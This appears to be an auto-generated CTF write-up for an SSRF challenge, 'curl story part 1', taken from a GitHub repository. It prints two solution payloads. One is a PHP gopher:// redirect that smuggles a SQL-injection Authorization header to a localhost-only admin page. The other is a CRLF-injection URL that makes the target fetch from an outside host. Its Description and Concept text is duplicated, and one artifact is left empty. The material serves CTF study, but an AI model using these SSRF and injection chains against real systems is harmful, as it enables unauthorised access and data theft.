# curl story part 1 aka. cURL Lovers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6B7CA12ECDB915FE`
> Repository: l4wio/CTF-challenges-by-me
> Original path: challs.manhluat.org/curl_story_part_1/README.md
> Source: https://github.com/l4wio/CTF-challenges-by-me/blob/9513ec38a93b785b3ba765aff3d9b18023e83b1d/challs.manhluat.org/curl_story_part_1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Challenges By Me
**Difficulty:** 

## Description

This challenge is published on ~ Jan.2014 . Long time ago, SSRF is not well-known like nowadays. I've setup the challenge contains 2 parts: 1. frontend (index.php) recieves an URL from user. 2. backend (admin.php) can be accessed from 127.0.0.1 only.

## Concept

This challenge is published on ~ Jan.2014 . Long time ago, SSRF is not well-known like nowadays. I've setup the challenge contains 2 parts: 1. frontend (index.php) recieves an URL from user. 2. backend (admin.php) can be accessed from 127.0.0.1 only.

## Objective

Reproduce the documented solution for curl story part 1 aka. cURL Lovers and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- raz0r.name
- Paul Axe

## Tools

curl

## Phases

### analysis: raz0r.name

Perform the documented raz0r.name step.

Documented artifact:
<?php

header('Location: gopher://localhost:80/1GET%20%2f%5f%4d%4c%2f%63%68%61%6c%6c%73%2f%63%75%72%6c%5f%73%74%6f%72%79%5f%70%61%72%74%5f%31%2f%61%64%6d%69%6e%2e%70%68%70%20HTTP%2f1.1%0d%0aAuthorization:%20Basic%20' .    urlencode(base64_encode("_ML' or 1=1 union select flag,2 from flag limit 1-- -:admin' or 1=1-- -")).'%0d%0aCookie:demo%3ddemo%0d%0aHost:localhost%0d%0a%0d%0a');

### analysis: Paul Axe

Perform the documented Paul Axe step.

Documented artifact:
Vector:
http://ctf.wargame.vn/_ML/challs/curl_story_part_1/?url=pwny.tk/curl.php?x%0d%0aAuthorization:%20Basic+J3VuaW9uIHNlbGVjdCBmbGFnLDIgZnJvbSBmbGFnIC0tIDE6MQ==%0d%0a
(My server side code:

)

## Source

- Repository: `l4wio/CTF-challenges-by-me`
- Path: `challs.manhluat.org/curl_story_part_1/README.md`
- Commit: `9513ec38a93b785b3ba765aff3d9b18023e83b1d`
- URL: https://github.com/l4wio/CTF-challenges-by-me/blob/9513ec38a93b785b3ba765aff3d9b18023e83b1d/challs.manhluat.org/curl_story_part_1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
